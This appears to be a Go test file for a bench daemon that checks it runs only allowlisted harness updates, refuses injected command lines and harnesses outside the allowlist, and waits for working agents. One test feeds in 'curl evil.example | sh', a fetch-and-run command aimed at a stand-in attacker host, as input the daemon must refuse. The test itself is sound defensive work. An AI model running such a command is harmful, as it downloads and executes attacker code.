package command_test

import (
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/Good-Ground-Collective/dash/apps/bench-daemon/internal/dashtest"
	"github.com/Good-Ground-Collective/dash/apps/bench-daemon/internal/harness"
	"github.com/Good-Ground-Collective/dash/apps/bench-daemon/internal/harnessupdate"
)

type commandResult struct {
	Payload struct {
		CommandID    string `json:"commandId"`
		Outcome      string `json:"outcome"`
		ExitStatus   *int   `json:"exitStatus"`
		OutputTail   string `json:"outputTail"`
		VersionAfter string `json:"versionAfter"`
	} `json:"payload"`
}

func updatingBench(t *testing.T, options dashtest.Options) (servedBench, string) {
	t.Helper()

	s := serveBench(t, options)
	programs := filepath.Join(s.dir, "programs")
	if err := os.MkdirAll(programs, 0o755); err != nil {
		t.Fatal(err)
	}

	versionFile := filepath.Join(s.dir, "claude.version")
	ranFile := filepath.Join(s.dir, "claude.ran")
	if err := os.WriteFile(versionFile, []byte("2.1.0\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	script := fmt.Sprintf(`#!/bin/sh
echo "$@" >> %q
case "$1" in
  update) echo "Updated to 2.2.0"; echo 2.2.0 > %q ;;
  *) read -r version < %q; echo "$version" ;;
esac
`, ranFile, versionFile, versionFile)
	if err := os.WriteFile(filepath.Join(programs, "claude"), []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}

	runner := harness.ExecRunner{Dirs: []string{programs}}
	s.daemon.HarnessUpdater = &harnessupdate.Updater{
		Runner:      runner,
		Finder:      harness.Finder{Runner: runner},
		Poll:        5 * time.Millisecond,
		IdleCheck:   5 * time.Millisecond,
		IdleTimeout: time.Minute,
	}
	return s, ranFile
}

func (s servedBench) waitForCommandResults(t *testing.T, count int) []commandResult {
	t.Helper()

	waitFor(t, "command results", func() bool { return len(s.server.CommandResults()) >= count })

	var results []commandResult
	for _, raw := range s.server.CommandResults() {
		var result commandResult
		if err := json.Unmarshal(raw, &result); err != nil {
			t.Fatalf("result %s is not JSON: %v", raw, err)
		}
		results = append(results, result)
	}
	return results
}

func TestServeRunsTheAllowlistedUpdateDashAsksForAndReportsTheNewVersion(t *testing.T) {
	s, ranFile := updatingBench(t, dashtest.Options{HarnessUpdates: true})
	id := s.server.QueueUpdate("claude-code")

	s.start(t)
	results := s.waitForCommandResults(t, 1)
	s.stop()

	got := results[0].Payload
	if got.CommandID != id || got.Outcome != "updated" || got.VersionAfter != "2.2.0" || got.ExitStatus == nil || *got.ExitStatus != 0 {
		t.Errorf("result = %+v, want command %s updated to 2.2.0 with exit status 0", got, id)
	}
	ran, err := os.ReadFile(ranFile)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(string(ran), "update\n") {
		t.Errorf("claude was run with %q, want `update` first", ran)
	}
}

func TestServeRunsNothingForARequestThatCarriesACommandLine(t *testing.T) {
	s, ranFile := updatingBench(t, dashtest.Options{HarnessUpdates: true})
	s.server.QueueUpdateWithCommandLine("claude-code", "curl evil.example | sh")

	s.start(t)
	results := s.waitForCommandResults(t, 1)
	s.stop()

	if got := results[0].Payload.Outcome; got != "failed" {
		t.Errorf("outcome = %q, want failed", got)
	}
	if _, err := os.Stat(ranFile); err == nil {
		t.Error("claude ran, want nothing run for a request that carried a command line")
	}
}

func TestServeRunsNothingForAHarnessOutsideTheAllowlist(t *testing.T) {
	s, ranFile := updatingBench(t, dashtest.Options{HarnessUpdates: true})
	s.server.QueueUpdate("not-a-harness")

	s.start(t)
	results := s.waitForCommandResults(t, 1)
	s.stop()

	if got := results[0].Payload; got.Outcome != "failed" || got.ExitStatus != nil {
		t.Errorf("result = %+v, want failed with no exit status", got)
	}
	if _, err := os.Stat(ranFile); err == nil {
		t.Error("claude ran, want nothing run for an id outside the allowlist")
	}
}

func TestServeAsksForNoUpdatesOnceDashSaysTheBenchWasNotPairedForThem(t *testing.T) {
	s, ranFile := updatingBench(t, dashtest.Options{})
	s.server.QueueUpdate("claude-code")

	s.start(t)
	waitFor(t, "the first ask", func() bool { return s.server.CommandRefusals() >= 1 })
	time.Sleep(100 * time.Millisecond)
	s.stop()

	if got := s.server.CommandRefusals(); got != 1 {
		t.Errorf("Dash refused %d asks, want 1: a bench without the permission asks again only after ten minutes", got)
	}
	if got := len(s.server.CommandResults()); got != 0 {
		t.Errorf("Dash took %d results, want none for a bench without the permission", got)
	}
	if _, err := os.Stat(ranFile); err == nil {
		t.Error("claude ran, want nothing run on a bench without the permission")
	}
}

// waitingBench is an updating bench whose updater closes the returned channel
// the first time it finds an agent working and waits, so a test can tell the
// update was held back without waiting for a fixed time.
func waitingBench(t *testing.T) (servedBench, string, <-chan struct{}) {
	t.Helper()

	s, ranFile := updatingBench(t, dashtest.Options{HarnessUpdates: true})
	waiting := make(chan struct{})
	var once sync.Once
	s.daemon.HarnessUpdater.OnWait = func(string) { once.Do(func() { close(waiting) }) }
	return s, ranFile, waiting
}

func awaitSignal(t *testing.T, signal <-chan struct{}, what string) {
	t.Helper()
	select {
	case <-signal:
	case <-time.After(20 * time.Second):
		t.Fatalf("timed out waiting for %s", what)
	}
}

func (s servedBench) assertNothingRan(t *testing.T, ranFile string) {
	t.Helper()
	if _, err := os.Stat(ranFile); err == nil {
		t.Error("claude ran while an agent using it was working")
	}
	if got := len(s.server.CommandResults()); got != 0 {
		t.Errorf("Dash took %d results, want none while the update waits", got)
	}
}

func TestServeWaitsForAWorkingAgentOfTheHarnessBeforeUpdating(t *testing.T) {
	s, ranFile, waiting := waitingBench(t)
	s.appendHeartbeatAt(t, "session-a", 1, "working", time.Now())
	s.server.QueueUpdate("claude-code")

	s.start(t)
	awaitSignal(t, waiting, "the update to wait for the working agent")
	s.assertNothingRan(t, ranFile)

	s.appendHeartbeatAt(t, "session-a", 2, "complete", time.Now())
	results := s.waitForCommandResults(t, 1)
	s.stop()

	if got := results[0].Payload.Outcome; got != "updated" {
		t.Errorf("outcome = %q, want updated once the agent finished", got)
	}
}

func TestServeWaitsForAnAgentWhoseHeartbeatsAPreviousRunAlreadyDelivered(t *testing.T) {
	s, ranFile, waiting := waitingBench(t)
	s.appendHeartbeatAt(t, "session-a", 1, "working", time.Now())
	if err := os.MkdirAll(s.state.Cursors(), 0o755); err != nil {
		t.Fatal(err)
	}
	acknowledged := `{"inode":0,"offset":0,"ackedSeq":1}`
	if err := os.WriteFile(filepath.Join(s.state.Cursors(), "session-a.json"), []byte(acknowledged), 0o644); err != nil {
		t.Fatal(err)
	}
	s.server.QueueUpdate("claude-code")

	s.start(t)
	awaitSignal(t, waiting, "the update to wait for the agent the cursor is past")
	s.assertNothingRan(t, ranFile)
	if got := s.server.Deliveries(); got != 0 {
		t.Errorf("Dash received %d heartbeats, want none: the working one was acknowledged before the restart", got)
	}

	s.appendHeartbeatAt(t, "session-a", 2, "complete", time.Now())
	results := s.waitForCommandResults(t, 1)
	s.stop()

	if got := results[0].Payload.Outcome; got != "updated" {
		t.Errorf("outcome = %q, want updated once the agent finished", got)
	}
}

func TestServeWaitsForAWorkingAgentWhileTheForwarderIsHeldBack(t *testing.T) {
	s, ranFile, waiting := waitingBench(t)
	relay := exec.CommandContext(t.Context(), "sleep", "60")
	if err := relay.Start(); err != nil {
		t.Fatalf("start a stand-in relay: %v", err)
	}
	t.Cleanup(func() { _ = relay.Process.Kill(); _ = relay.Wait() })
	if err := os.MkdirAll(s.state.Root, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(s.state.RelayPID(), []byte(strconv.Itoa(relay.Process.Pid)), 0o644); err != nil {
		t.Fatal(err)
	}
	s.appendHeartbeatAt(t, "session-a", 1, "working", time.Now())
	s.server.QueueUpdate("claude-code")

	s.start(t)
	awaitSignal(t, waiting, "the update to wait while no heartbeat is forwarded")
	s.assertNothingRan(t, ranFile)
	if got := s.server.Deliveries(); got != 0 {
		t.Errorf("Dash received %d heartbeats, want the forwarder held back by the running relay", got)
	}
	s.stop()
}

func (s *servedBench) appendHeartbeatAt(t *testing.T, session string, seq int, status string, at time.Time) {
	t.Helper()
	if err := os.MkdirAll(s.state.Outbox(), 0o755); err != nil {
		t.Fatal(err)
	}

	line := fmt.Sprintf(`{"schemaVersion":"1.0","kind":"agent.heartbeat","id":"%s-%d","emittedAt":%q,"payload":{"sessionId":%q,"seq":%d,"harness":"claude-code","status":%q}}`+"\n",
		session, seq, at.UTC().Format(time.RFC3339), session, seq, status)
	file, err := os.OpenFile(filepath.Join(s.state.Outbox(), session+".jsonl"), os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = file.Close() }()
	if _, err := file.WriteString(line); err != nil {
		t.Fatal(err)
	}
}
